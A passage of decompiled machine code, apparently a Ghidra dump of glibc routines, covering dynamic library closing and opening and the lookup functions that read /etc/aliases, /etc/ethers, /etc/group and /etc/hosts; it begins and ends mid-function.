            *(int *)(lVar26 + 0x42c) = iVar32;
            *(byte *)(lVar26 + 0x365) = *(byte *)(lVar26 + 0x365) & 0xf3;
            plVar38[lVar33] = lVar26;
            lVar33 = lVar33 + 1;
            lVar26 = *(long *)(lVar26 + 0x18);
          } while (lVar26 != 0);
          if (iVar32 + 1U != uVar6) {
LAB_00493350:
            FUN_00460a80("idx == nloaded","dl-close.c",0x9a,"_dl_close_worker");
          }
          if (param_1 != (undefined1 *)0x0) {
            iVar32 = *(int *)(param_1 + 0x42c);
            lVar26 = *plVar38;
            plVar38[iVar32] = lVar26;
            *(int *)(lVar26 + 0x42c) = iVar32;
            *plVar38 = (long)param_1;
            *(undefined4 *)(param_1 + 0x42c) = 0;
          }
          uVar42 = 0;
          do {
            while( true ) {
              lVar26 = plVar38[(int)uVar42];
              if ((*(ushort *)(lVar26 + 0x364) >> 0xb & 1) == 0) break;
LAB_004928f0:
              uVar42 = uVar42 + 1;
              if (uVar6 <= uVar42) goto LAB_00492a80;
            }
            if (((((*(ushort *)(lVar26 + 0x364) & 3) != 2) || (*(int *)(lVar26 + 0x360) != 0)) ||
                ((*(byte *)(lVar26 + 0x367) & 1) != 0)) ||
               ((*(long *)(lVar26 + 0x4a0) != 0 || ((*(ushort *)(lVar26 + 0x364) >> 10 & 1) != 0))))
            {
              lVar33 = *(long *)(lVar26 + 0x408);
              *(undefined4 *)(lVar26 + 0x42c) = 0xffffffff;
              *(byte *)(lVar26 + 0x365) = *(byte *)(lVar26 + 0x365) | 0xc;
              if ((lVar33 != 0) && (lVar28 = *(long *)(lVar33 + 8), lVar28 != 0)) {
                plVar34 = (long *)(lVar33 + 8);
                do {
                  uVar43 = *(uint *)(lVar28 + 0x42c);
                  uVar18 = uVar42;
                  if (uVar43 != 0xffffffff) {
                    if ((int)uVar43 < 0 || uVar6 <= uVar43) {
                      FUN_00460a80("(*lp)->l_idx >= 0 && (*lp)->l_idx < nloaded","dl-close.c",0xca,
                                   "_dl_close_worker");
                    }
                    if ((*(ushort *)(lVar28 + 0x364) >> 10 & 1) == 0) {
                      *(ushort *)(lVar28 + 0x364) = *(ushort *)(lVar28 + 0x364) | 0x400;
                      uVar18 = *(int *)(*plVar34 + 0x42c) - 1;
                      if ((int)uVar42 < *(int *)(*plVar34 + 0x42c)) {
                        uVar18 = uVar42;
                      }
                    }
                  }
                  uVar42 = uVar18;
                  plVar34 = plVar34 + 1;
                  lVar28 = *plVar34;
                } while (lVar28 != 0);
              }
              puVar27 = *(uint **)(lVar26 + 0x410);
              if ((puVar27 != (uint *)0x0) && (*puVar27 != 0)) {
                puVar2 = puVar27 + (ulong)*puVar27 * 2;
                do {
                  lVar26 = *(long *)(puVar27 + 2);
                  uVar43 = *(uint *)(lVar26 + 0x42c);
                  uVar18 = uVar42;
                  if (uVar43 != 0xffffffff) {
                    if ((int)uVar43 < 0 || uVar6 <= uVar43) {
                      FUN_00460a80("jmap->l_idx >= 0 && jmap->l_idx < nloaded","dl-close.c",0xe3,
                                   "_dl_close_worker");
                    }
                    if ((*(ushort *)(lVar26 + 0x364) >> 10 & 1) == 0) {
                      *(ushort *)(lVar26 + 0x364) = *(ushort *)(lVar26 + 0x364) | 0x400;
                      uVar18 = uVar43 - 1;
                      if ((int)uVar42 < (int)uVar43) {
                        uVar18 = uVar42;
                      }
                    }
                  }
                  uVar42 = uVar18;
                  puVar27 = puVar27 + 2;
                } while (puVar2 != puVar27);
              }
              goto LAB_004928f0;
            }
            uVar42 = uVar42 + 1;
          } while (uVar42 < uVar6);
LAB_00492a80:
          iVar32 = 0;
          FUN_00495808(plVar38,uVar37,param_1 != (undefined1 *)0x0,1);
          uVar25 = 0;
          uVar42 = 0xffffffff;
          bVar39 = false;
          bVar1 = false;
          do {
            while( true ) {
              lVar26 = plVar38[uVar25];
              if (*(long *)(lVar26 + 0x30) != lVar40) {
                FUN_00460a80("imap->l_ns == nsid","dl-close.c",0xfe,"_dl_close_worker");
              }
              uVar8 = *(ushort *)(lVar26 + 0x364);
              uVar43 = (uint)uVar25;
              if ((uVar8 >> 10 & 1) != 0) break;
              if (((uVar8 & 3) != 2) || ((*(byte *)(lVar26 + 0x367) & 1) != 0)) {
                FUN_00460a80("imap->l_type == lt_loaded && !imap->l_nodelete_active","dl-close.c",
                             0x102,"_dl_close_worker");
              }
              if ((uVar8 >> 4 & 1) != 0) {
                FUN_00482c90(0,FUN_004a4500,lVar26);
                uVar8 = *(ushort *)(lVar26 + 0x364);
              }
              iVar32 = iVar32 + (uVar8 >> 5 & 1);
              if (uVar43 < uVar42) {
                uVar42 = uVar43;
              }
              bVar39 = true;
              *(byte *)(lVar26 + 0x366) = *(byte *)(lVar26 + 0x366) | 4;
LAB_00492ae4:
              uVar25 = uVar25 + 1;
              if (uVar37 == uVar25) goto LAB_00492c70;
            }
            if ((uVar8 & 3) != 2) goto LAB_00492ae4;
            if (*(long *)(lVar26 + 0x308) == 0) {
              lVar33 = *(long *)(lVar26 + 0x408);
              if (lVar33 == 0) {
                plVar34 = *(long **)(lVar26 + 0x3d0);
                uVar36 = 1;
                lVar35 = *plVar34;
                lVar33 = 0;
                if (lVar35 == 0) goto LAB_00492c44;
LAB_00492b34:
                lVar28 = 8;
                bVar10 = false;
                lVar19 = lVar35;
LAB_00492b74:
                do {
                  if (lVar26 + 0x318 != lVar19) {
                    if (*(long *)(lVar19 + -0x2d8) != lVar40) {
                      FUN_00460a80("tmap->l_ns == nsid","dl-close.c",0x149,"_dl_close_worker");
                    }
                    if (*(int *)(lVar19 + 0x124) != -1) {
                      lVar19 = *(long *)((long)plVar34 + lVar28);
                      bVar10 = true;
                      lVar28 = lVar28 + 8;
                      if (lVar19 == 0) break;
                      goto LAB_00492b74;
                    }
                  }
                  lVar19 = *(long *)((long)plVar34 + lVar28);
                  uVar36 = uVar36 + 1;
                  lVar28 = lVar28 + 8;
                } while (lVar19 != 0);
                if (bVar10) {
                  plVar3 = (long *)(lVar26 + 0x3a8);
                  if (plVar34 == plVar3 || 3 < uVar36) {
                    lVar28 = *(long *)(lVar26 + 0x3c8);
                    plVar20 = (long *)FUN_00439ba0(lVar28 << 3);
                    if (plVar20 == (long *)0x0) {
                      FUN_00482c20(0xc,"dlclose",0,"cannot create scope list");
                    }
                  }
                  else {
                    lVar28 = 4;
                    plVar20 = plVar3;
                  }
                  lVar19 = 0;
                  plVar29 = plVar34 + 1;
                  do {
                    while ((lVar26 + 0x318 != lVar35 && (*(int *)(lVar35 + 0x124) != -1))) {
                      lVar21 = lVar19;
                      if (lVar33 != 0) {
                        lVar21 = lVar19 + 1;
                        plVar20[lVar19] = lVar33;
                        lVar33 = 0;
                      }
                      lVar35 = *plVar29;
                      lVar19 = lVar21;
                      plVar29 = plVar29 + 1;
                      if (lVar35 == 0) goto LAB_00492c2c;
                    }
                    plVar20[lVar19] = lVar35;
                    lVar21 = lVar19 + 1;
                    lVar35 = *plVar29;
                    lVar19 = lVar21;
                    plVar29 = plVar29 + 1;
                  } while (lVar35 != 0);
LAB_00492c2c:
                  plVar20[lVar21] = 0;
                  *(long **)(lVar26 + 0x3d0) = plVar20;
                  if (plVar34 == plVar3) {
                    *(long *)(lVar26 + 0x3c8) = lVar28;
                    bVar1 = bVar10;
                  }
                  else {
                    iVar16 = FUN_00486520(plVar34);
                    bVar1 = iVar16 == 0 && bVar1;
                    *(long *)(lVar26 + 0x3c8) = lVar28;
                  }
                }
                else if (lVar33 != 0) goto LAB_00492cb4;
              }
              else {
                if (*(long *)(lVar33 + 8) == 0) {
                  lVar28 = 0x10;
                  uVar18 = 1;
                }
                else {
                  uVar18 = 1;
                  do {
                    uVar17 = uVar18;
                    uVar18 = uVar17 + 1;
                  } while (*(long *)(lVar33 + (ulong)uVar18 * 8) != 0);
                  lVar28 = (ulong)(uVar17 + 2) << 3;
                }
                plVar34 = *(long **)(lVar26 + 0x3d0);
                lVar35 = *plVar34;
                *(long *)(lVar26 + 0x308) = lVar33 + lVar28;
                *(uint *)(lVar26 + 0x310) = uVar18;
                if (lVar35 != 0) {
                  lVar33 = lVar26 + 0x308;
                  uVar36 = 2;
                  goto LAB_00492b34;
                }
LAB_00492cb4:
                *(undefined8 *)(lVar26 + 0x308) = 0;
                *(undefined4 *)(lVar26 + 0x310) = 0;
              }
            }
            else {
              plVar34 = *(long **)(lVar26 + 0x3d0);
              lVar33 = 0;
              uVar36 = 1;
              lVar35 = *plVar34;
              if (lVar35 != 0) goto LAB_00492b34;
            }
LAB_00492c44:
            if ((*(long *)(lVar26 + 0x328) != 0) &&
               (*(int *)(*(long *)(lVar26 + 0x328) + 0x42c) != -1)) {
              *(undefined8 *)(lVar26 + 0x328) = 0;
            }
            uVar25 = uVar25 + 1;
            if (uVar43 < uVar42) {
              uVar42 = uVar43;
            }
          } while (uVar37 != uVar25);
LAB_00492c70:
          if (bVar39) {
            uVar22 = FUN_0044e5a0(lVar40);
            FUN_0044e600(uVar22,2);
            cVar7 = *PTR_DAT_0051fb58;
            if (iVar32 == 0) {
              if ((cVar7 == '\0') &&
                 ((bVar1 || ((*(long **)PTR_DAT_0051fe08 != (long *)0x0 &&
                             (**(long **)PTR_DAT_0051fe08 != 0)))))) {
LAB_00492da4:
                puVar11 = PTR_DAT_0051fe08;
                FUN_00486600();
                plVar34 = *(long **)puVar11;
                if (plVar34 != (long *)0x0) {
                  lVar26 = *plVar34;
                  while (lVar26 != 0) {
                    *plVar34 = lVar26 + -1;
                    FUN_0043a32c(plVar34[lVar26]);
                    lVar26 = *plVar34;
                  }
                }
              }
            }
            else {
              plVar34 = *(long **)(puVar13 + lVar40 * 0x78 + 0x10);
              for (uVar43 = *(uint *)(plVar34 + 1); uVar37 = (ulong)uVar43, uVar25 = uVar37,
                  uVar43 != 0; uVar43 = uVar43 - 1) {
                lVar26 = *plVar34;
                if ((*(byte *)(*(long *)(lVar26 + (ulong)(uVar43 - 1) * 8) + 0x366) >> 2 & 1) == 0)
                {
                  if (*(uint *)(plVar34 + 1) != iVar32 + uVar43) {
                    uVar36 = 0;
                    uVar25 = 0;
                    do {
                      lVar33 = *(long *)(lVar26 + uVar36 * 8);
                      if ((*(byte *)(lVar33 + 0x366) >> 2 & 1) == 0) {
                        if ((int)uVar25 != (int)uVar36) {
                          *(long *)(lVar26 + uVar25 * 8) = lVar33;
                        }
                        uVar25 = (ulong)((int)uVar25 + 1);
                      }
                      uVar36 = uVar36 + 1;
                    } while (uVar36 != uVar37);
                  }
                  break;
                }
              }
              *(int *)(plVar34 + 1) = (int)uVar25;
              if (cVar7 == '\0') goto LAB_00492da4;
            }
            FUN_00433670(PTR_DAT_0051fb90);
            FUN_00433670(PTR_DAT_0051ff40);
            puVar12 = PTR_DAT_0051ff38;
            puVar11 = PTR_DAT_0051fbc0;
            if (uVar42 < uVar6) {
              plVar38 = plVar38 + uVar42;
              lVar26 = lVar40 * 0x78;
              bVar1 = false;
              uVar25 = 0;
              uVar37 = 0;
              do {
                while( true ) {
                  lVar33 = *plVar38;
                  if ((*(ushort *)(lVar33 + 0x364) >> 10 & 1) != 0) break;
                  if ((*(ushort *)(lVar33 + 0x364) & 3) != 2) {
                    FUN_00460a80("imap->l_type == lt_loaded","dl-close.c",0x1f0,"_dl_close_worker");
                  }
                  uVar36 = uVar25;
                  uVar41 = uVar37;
                  if (*(long *)(lVar33 + 0x478) != 0) {
                    if ((*(long *)PTR_DAT_0051fd60 != 0) &&
                       (uVar24 = FUN_00492600(*(undefined8 *)(lVar33 + 0x498),
                                              *(long *)PTR_DAT_0051fd60,0,
                                              *(ulong *)(lVar33 + 0x360) >> 0x24 & 1),
                       (uVar24 & 1) == 0)) {
                      *(undefined8 *)PTR_DAT_0051fc70 = *(undefined8 *)PTR_DAT_0051feb0;
                    }
                    lVar28 = *(long *)(lVar33 + 0x490);
                    bVar1 = bVar39;
                    if (1 < lVar28 + 1U) {
                      if (uVar37 == 0) {
                        uVar36 = lVar28 + *(long *)(lVar33 + 0x478);
                        uVar41 = *(ulong *)(lVar33 + 0x488);
                      }
                      else {
                        uVar30 = *(ulong *)(lVar33 + 0x488);
                        uVar24 = lVar28 + *(long *)(lVar33 + 0x478);
                        uVar36 = uVar24;
                        if ((uVar25 != uVar30) &&
                           (uVar36 = uVar25, uVar41 = uVar30, uVar37 != uVar24)) {
                          if (*(ulong *)PTR_DAT_0051fba8 == uVar24) {
                            *(ulong *)PTR_DAT_0051fba8 = uVar30;
                            uVar41 = uVar37;
                          }
                          else if (*(ulong *)PTR_DAT_0051fba8 == uVar25) {
                            *(ulong *)PTR_DAT_0051fba8 = uVar37;
                            uVar36 = uVar24;
                          }
                          else {
                            uVar36 = uVar24;
                            if (uVar30 <= uVar25) {
                              uVar36 = uVar25;
                              uVar41 = uVar37;
                            }
                          }
                        }
                      }
                    }
                  }
                  if ((param_2 & 1) != 0) {
                    FUN_00433670(puVar13 + lVar26 + 0x28);
                    puVar23 = *(undefined4 **)(puVar13 + lVar26 + 0x58);
                    if ((puVar23 != (undefined4 *)0x0) && (*(long *)(puVar13 + lVar26 + 0x60) != 0))
                    {
                      puVar5 = puVar23 + *(long *)(puVar13 + lVar26 + 0x60) * 8;
                      do {
                        if ((*(long *)(puVar23 + 2) != 0) && (*(long *)(puVar23 + 6) == lVar33)) {
                          lVar28 = *(long *)(puVar13 + lVar26 + 0x68);
                          *puVar23 = 0;
                          *(undefined8 *)(puVar23 + 2) = 0;
                          *(long *)(puVar13 + lVar26 + 0x68) = lVar28 + -1;
                        }
                        puVar23 = puVar23 + 8;
                      } while (puVar5 != puVar23);
                    }
                    FUN_00433ff0(puVar13 + lVar26 + 0x28);
                  }
                  FUN_00496560(lVar33);
                  if (lVar40 != 0) {
                    FUN_00460a80("nsid == LM_ID_BASE","dl-close.c",0x27e,"_dl_close_worker");
                  }
                  lVar28 = *(long *)(lVar33 + 0x20);
                  if (lVar28 == 0) {
                    FUN_00460a80("imap->l_prev != NULL","dl-close.c",0x27f,"_dl_close_worker");
                  }
                  lVar35 = *(long *)(lVar33 + 0x18);
                  *(long *)(lVar28 + 0x18) = lVar35;
                  *(int *)(puVar13 + 8) = *(int *)(puVar13 + 8) + -1;
                  if (lVar35 != 0) {
                    *(long *)(lVar35 + 0x20) = lVar28;
                  }
                  FUN_00494224(lVar33);
                  FUN_0043a32c(*(undefined8 *)(lVar33 + 0x330));
                  if (*(long *)(lVar33 + 0x390) != -1) {
                    FUN_0043a32c();
                  }
                  FUN_0043a32c(*(undefined8 *)(lVar33 + 0x410));
                  if ((*(uint *)puVar11 >> 6 & 1) != 0) {
                    FUN_004531c8("\nfile=%s [%lu];  destroying link map\n",
                                 *(undefined8 *)(lVar33 + 8),*(undefined8 *)(lVar33 + 0x30));
                  }
                  FUN_0043a32c(*(undefined8 *)(lVar33 + 8));
                  lVar28 = *(long *)(lVar33 + 0x38);
                  do {
                    lVar35 = *(long *)(lVar28 + 8);
                    if (*(int *)(lVar28 + 0x10) == 0) {
                      FUN_0043a32c(lVar28);
                    }
                    lVar28 = lVar35;
                  } while (lVar35 != 0);
                  FUN_0043a32c(*(undefined8 *)(lVar33 + 0x408));
                  if (*(long *)(lVar33 + 0x3d0) != lVar33 + 0x3a8) {
                    FUN_0043a32c();
                  }
                  if ((*(ushort *)(lVar33 + 0x364) >> 0xc & 1) != 0) {
                    FUN_0043a32c(*(undefined8 *)(lVar33 + 0x2f0));
                  }
                  if (*(long *)(lVar33 + 0x370) != -1) {
                    FUN_0043a32c();
                  }
                  if (*(long *)(lVar33 + 0x3f8) != -1) {
                    FUN_0043a32c();
                  }
                  if (*(long *)puVar12 == lVar33) {
                    *(undefined8 *)puVar12 = 0;
                  }
                  plVar38 = plVar38 + 1;
                  FUN_0043a32c(lVar33);
                  uVar25 = uVar36;
                  uVar37 = uVar41;
                  if (plVar38 ==
                      (long *)(puVar14 +
                              ((ulong)((uVar6 - 1) - uVar42) + (ulong)uVar42) * 8 + lVar31 + 0x18))
                  goto LAB_00492f78;
                }
                plVar38 = plVar38 + 1;
              } while (plVar38 !=
                       (long *)(puVar14 +
                               ((ulong)((uVar6 - 1) - uVar42) + (ulong)uVar42) * 8 + lVar31 + 0x18))
              ;
LAB_00492f78:
              FUN_00433ff0(PTR_DAT_0051ff40);
              if (bVar1) {
                if (*(long *)PTR_DAT_0051fe30 + 1 == 0) {
                  FUN_00453440(
                              "TLS generation counter wrapped!  Please report as described in <https://bugs.launchpad.net/ubuntu/+source/glibc/+bugs>.\n"
                              );
                }
                *(long *)PTR_DAT_0051fe30 = *(long *)PTR_DAT_0051fe30 + 1;
                if (*(ulong *)PTR_DAT_0051fba8 == uVar25) {
                  *(ulong *)PTR_DAT_0051fba8 = uVar37;
                }
              }
            }
            else {
              FUN_00433ff0(PTR_DAT_0051ff40);
            }
            FUN_00433ff0(PTR_DAT_0051fb90);
            FUN_0044e600(uVar22,0);
            if ((*(long *)(puVar13 + lVar40 * 0x78) == 0) &&
               (*(long *)PTR_DAT_0051fe00 + -1 == lVar40)) {
              *(long *)PTR_DAT_0051fe00 = lVar40;
            }
          }
        }
        if (DAT_00534ba0 != 2) {
          DAT_00534ba0 = 0;
          return auStack_e0;
        }
        param_1 = (undefined1 *)0x0;
      } while( true );
    }
    DAT_00534ba0 = 2;
  }
  if ((*(uint *)PTR_DAT_0051fbc0 >> 6 & 1) != 0) {
    param_1 = (undefined1 *)
              FUN_004531c8("\nclosing file=%s; direct_opencount=%u\n",*(undefined8 *)(param_1 + 8));
  }
  return param_1;
}

// ---- FUN_004948ac @ 004948ac ----

long FUN_004948ac(undefined8 param_1,uint param_2,undefined8 param_3,long param_4,undefined4 param_5
                 ,undefined8 param_6,undefined8 param_7)

{
  int iVar1;
  undefined4 uVar2;
  long lVar3;
  undefined8 local_b0;
  uint local_a8;
  long local_a0;
  long local_98;
  long local_90;
  undefined4 local_88;
  byte local_84;
  undefined4 local_80;
  undefined8 local_78;
  undefined8 uStack_70;
  undefined1 auStack_60 [8];
  long local_58;
  long local_48;
  
  if ((param_2 & 3) != 0) {
    FUN_00433670(PTR_DAT_0051fec8);
    if (param_4 == -1) {
      FUN_00433ff0(PTR_DAT_0051fec8);
      FUN_00482c20(0x16,param_1,0,"no more namespaces available for dlmopen()");
    }
    if ((param_4 + 2U & 0xfffffffffffffffd) != 0) {
      FUN_00482c20(0x16,param_1,0,"invalid target namespace in dlmopen()");
    }
    local_b0 = param_1;
    local_a8 = param_2;
    local_90 = param_4;
    local_80 = param_5;
    local_78 = param_6;
    uStack_70 = param_7;
    if (((param_4 == -2) || (lVar3 = FUN_0043c200(param_1,0x24), lVar3 != 0)) ||
       (lVar3 = FUN_0043c200(param_1,0x2f), lVar3 == 0)) {
      iVar1 = FUN_00493800(param_3,auStack_60);
      if (iVar1 != 0) {
        local_48 = *(long *)PTR_PTR_0051ffe0;
      }
      lVar3 = local_90;
      local_a0 = local_48;
      if (local_90 == -2) {
        lVar3 = *(long *)(local_48 + 0x30);
        local_90 = lVar3;
      }
    }
    else {
      lVar3 = 0;
      local_a0 = 0;
    }
    local_98 = FUN_004514c0(lVar3,param_1);
    if ((((local_98 != 0) && (*(long *)(local_98 + 0x308) != 0)) &&
        (((param_2 >> 8 & 1) == 0 || ((*(ushort *)(local_98 + 0x364) >> 5 & 1) != 0)))) &&
       (((param_2 >> 0xc & 1) == 0 || ((*(byte *)(local_98 + 0x367) & 1) != 0)))) {
      *(int *)(local_98 + 0x360) = *(int *)(local_98 + 0x360) + 1;
      FUN_00433ff0(PTR_DAT_0051fec8);
      return local_98;
    }
    uVar2 = FUN_00482c90(auStack_60,FUN_00494530,&local_b0);
    FUN_0045544c();
    if (-1 < local_90) {
      *(undefined4 *)(PTR_PTR_0051ffe0 + local_90 * 0x78 + 0x1c) = local_88;
    }
    if (local_58 == 0) {
      lVar3 = FUN_0044e5a0();
      if (*(int *)(lVar3 + 0x18) != 0) {
        FUN_00460a80("r_state == RT_CONSISTENT","dl-open.c",0x3b4,"_dl_open");
      }
      FUN_00433ff0(PTR_DAT_0051fec8);
      return local_98;
    }
    if ((local_84 & 1) == 0) {
      *(undefined8 *)(PTR_PTR_0051ffe0 + local_90 * 0x78 + 0x20) = 0;
    }
    if (local_98 != 0) {
      FUN_004927a0(local_98,1);
    }
    FUN_00433ff0(PTR_DAT_0051fec8);
    param_1 = FUN_00482bcc(uVar2,auStack_60,0);
  }
  FUN_00482c20(0x16,param_1,0,"invalid mode for dlopen()");
}

// ---- FUN_0049f36c @ 0049f36c ----

void FUN_0049f36c(void)

{
  FUN_004ad384(0,"/etc/aliases");
  return;
}

// ---- FUN_0049f3ac @ 0049f3ac ----

int FUN_0049f3ac(long param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  undefined8 *local_40;
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_004ad1c0(&local_40,0,"/etc/aliases",param_4,0);
  if (iVar1 == 1) {
    *(undefined4 *)(param_1 + 0x18) = 1;
    do {
      iVar1 = FUN_0049ee00(*local_40,0,param_1,param_2,param_3,param_4);
    } while (iVar1 == 2);
    FUN_004ad344(local_40);
  }
  if (local_38 - *(long *)PTR_DAT_0051fb38 == 0) {
    return iVar1;
  }
  FUN_00446880(PTR_DAT_0051fb38,iVar1,0,local_38 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_0049f484 @ 0049f484 ----

int FUN_0049f484(long param_1,long param_2,undefined8 param_3,undefined8 param_4,undefined8 param_5)

{
  int iVar1;
  long lVar2;
  
  if (param_1 == 0) {
    lVar2 = tpidr_el0;
    *(undefined4 *)(lVar2 + 0x50) = 0x16;
    return -1;
  }
  lVar2 = FUN_004ad520("/etc/aliases");
  if (lVar2 == 0) {
    lVar2 = tpidr_el0;
    iVar1 = -2;
    if (*(int *)(lVar2 + 0x50) != 0xb) {
      return -1;
    }
  }
  else {
    *(undefined4 *)(param_2 + 0x18) = 1;
    do {
      iVar1 = FUN_0049ee00(lVar2,param_1,param_2,param_3,param_4,param_5);
    } while (iVar1 == 2);
    FUN_00429f80(lVar2);
  }
  return iVar1;
}

// ---- FUN_0049f8b0 @ 0049f8b0 ----

void FUN_0049f8b0(void)

{
  FUN_004ad384(1,"/etc/ethers");
  return;
}

// ---- FUN_0049f900 @ 0049f900 ----

int FUN_0049f900(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  undefined8 *local_40;
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_004ad1c0(&local_40,1,"/etc/ethers",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_0049f760(*local_40,param_1,param_2,param_3,param_4);
    FUN_004ad344(local_40);
  }
  if (local_38 - *(long *)PTR_DAT_0051fb38 == 0) {
    return iVar1;
  }
  FUN_00446880(PTR_DAT_0051fb38,iVar1,0,local_38 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_0049f9d0 @ 0049f9d0 ----

int FUN_0049f9d0(undefined8 param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4,
                undefined8 param_5)

{
  int iVar1;
  int iVar2;
  long lVar3;
  
  lVar3 = FUN_004ad520("/etc/ethers");
  if (lVar3 == 0) {
    lVar3 = tpidr_el0;
    return (*(int *)(lVar3 + 0x50) != 0xb) - 2;
  }
  do {
    iVar2 = FUN_0049f760(lVar3,param_2,param_3,param_4,param_5);
    if (iVar2 != 1) break;
    iVar1 = FUN_0043c180(*param_2,param_1);
  } while (iVar1 != 0);
  FUN_00429f80(lVar3);
  return iVar2;
}

// ---- FUN_0049fab0 @ 0049fab0 ----

int FUN_0049fab0(int *param_1,long param_2,undefined8 param_3,undefined8 param_4,undefined8 param_5)

{
  int iVar1;
  long lVar2;
  
  lVar2 = FUN_004ad520("/etc/ethers");
  if (lVar2 == 0) {
    lVar2 = tpidr_el0;
    return (*(int *)(lVar2 + 0x50) != 0xb) - 2;
  }
  do {
    iVar1 = FUN_0049f760(lVar2,param_2,param_3,param_4,param_5);
    if (iVar1 != 1) break;
  } while ((*(int *)(param_2 + 8) != *param_1) || (*(short *)(param_2 + 0xc) != (short)param_1[1]));
  FUN_00429f80(lVar2);
  return iVar1;
}

// ---- FUN_0049fcf0 @ 0049fcf0 ----

void FUN_0049fcf0(void)

{
  FUN_004ad384(2,"/etc/group");
  return;
}

// ---- FUN_0049fd40 @ 0049fd40 ----

int FUN_0049fd40(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  undefined8 *local_40;
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_004ad1c0(&local_40,2,"/etc/group",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_0049fba0(*local_40,param_1,param_2,param_3,param_4);
    FUN_004ad344(local_40);
  }
  if (local_38 - *(long *)PTR_DAT_0051fb38 == 0) {
    return iVar1;
  }
  FUN_00446880(PTR_DAT_0051fb38,iVar1,0,local_38 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_0049fe10 @ 0049fe10 ----

int FUN_0049fe10(char *param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4,
                undefined8 param_5)

{
  int iVar1;
  int iVar2;
  long lVar3;
  
  lVar3 = FUN_004ad520("/etc/group");
  if (lVar3 == 0) {
    lVar3 = tpidr_el0;
    return (*(int *)(lVar3 + 0x50) != 0xb) - 2;
  }
  do {
    iVar1 = FUN_0049fba0(lVar3,param_2,param_3,param_4,param_5);
    if (iVar1 != 1) break;
  } while (((*param_1 - 0x2bU & 0xfd) == 0) || (iVar2 = FUN_0043c380(param_1,*param_2), iVar2 != 0))
  ;
  FUN_00429f80(lVar3);
  return iVar1;
}

// ---- FUN_0049ff0c @ 0049ff0c ----

int FUN_0049ff0c(int param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4,
                undefined8 param_5)

{
  int iVar1;
  long lVar2;
  
  lVar2 = FUN_004ad520("/etc/group");
  if (lVar2 == 0) {
    lVar2 = tpidr_el0;
    return (*(int *)(lVar2 + 0x50) != 0xb) - 2;
  }
  do {
    iVar1 = FUN_0049fba0(lVar2,param_2,param_3,param_4,param_5);
    if (iVar1 != 1) break;
  } while ((*(int *)(param_2 + 2) != param_1) || ((*(char *)*param_2 - 0x2bU & 0xfd) == 0));
  FUN_00429f80(lVar2);
  return iVar1;
}

// ---- FUN_004a0be8 @ 004a0be8 ----

void FUN_004a0be8(void)

{
  FUN_004ad384(3,"/etc/hosts");
  return;
}

// ---- FUN_004a0c28 @ 004a0c28 ----

int FUN_004a0c28(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
                undefined8 param_5)

{
  int iVar1;
  undefined8 *local_50;
  long local_48;
  
  local_48 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_004ad1c0(&local_50,3,"/etc/hosts");
  if (iVar1 == 1) {
    iVar1 = FUN_004a0000(*local_50,param_1,param_2,param_3,param_4,param_5,2,0);
    FUN_004ad344(local_50);
  }
  if (local_48 - *(long *)PTR_DAT_0051fb38 == 0) {
    return iVar1;
  }
  FUN_00446880(PTR_DAT_0051fb38,iVar1,0,local_48 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_004a0d0c @ 004a0d0c ----

int FUN_004a0d0c(undefined8 param_1,int param_2,undefined4 param_3,long param_4,undefined8 param_5,
                undefined8 param_6,undefined8 param_7,undefined8 param_8)

{
  int iVar1;
  int iVar2;
  long lVar3;
  
  lVar3 = FUN_004ad520("/etc/hosts");
  if (lVar3 == 0) {
    lVar3 = tpidr_el0;
    iVar1 = (*(int *)(lVar3 + 0x50) != 0xb) - 2;
  }
  else {
    do {
      iVar1 = FUN_004a0000(lVar3,param_4,param_5,param_6,param_7,param_8,param_3,
                           (ulong)(param_2 == 0x10) << 3);
      if (iVar1 != 1) break;
    } while ((*(int *)(param_4 + 0x14) != param_2) ||
            (iVar2 = FUN_0043bcc0(param_1,**(undefined8 **)(param_4 + 0x18),param_2), iVar2 != 0));
    FUN_00429f80(lVar3);
  }
  return iVar1;
}

// ---- FUN_004a0e20 @ 004a0e20 ----

int FUN_004a0e20(undefined8 param_1,undefined4 param_2,undefined8 *param_3,long param_4,
                ulong param_5,undefined8 param_6,undefined8 param_7,undefined8 param_8,
                undefined8 *param_9)

{
  bool bVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  ulong uVar5;
  long lVar6;
  long *plVar7;
  
  uVar5 = -param_4 & 7;
  lVar6 = param_5 - uVar5;
  if (param_5 <= uVar5) {
    lVar6 = 0;
  }
  lVar3 = FUN_004ad520("/etc/hosts");
  if (lVar3 == 0) {
    lVar6 = tpidr_el0;
    iVar2 = (*(int *)(lVar6 + 0x50) != 0xb) - 2;
  }
  else {
    while (iVar2 = FUN_004a0000(lVar3,param_3,param_4 + uVar5,lVar6,param_6,param_7,param_2,0),
          iVar2 == 1) {
      iVar2 = FUN_0043c180(param_1,*param_3);
      if (iVar2 == 0) {
LAB_004a0ee8:
        bVar1 = true;
        iVar2 = 1;
        if ((*(uint *)(PTR_DAT_0051fd40 + 0x40) >> 4 & 1) != 0) {
          iVar2 = FUN_004a04a0(lVar3,param_1,param_2,param_3,param_4 + uVar5,lVar6,param_6,param_7);
          bVar1 = iVar2 == 1;
        }
        FUN_00429f80(lVar3);
        if (param_9 == (undefined8 *)0x0 || !bVar1) {
          return iVar2;
        }
        *param_9 = *param_3;
        return iVar2;
      }
      plVar7 = (long *)param_3[1];
      lVar4 = *plVar7;
      while (lVar4 != 0) {
        iVar2 = FUN_0043c180(param_1);
        if (iVar2 == 0) goto LAB_004a0ee8;
        plVar7 = plVar7 + 1;
        lVar4 = *plVar7;
      }
    }
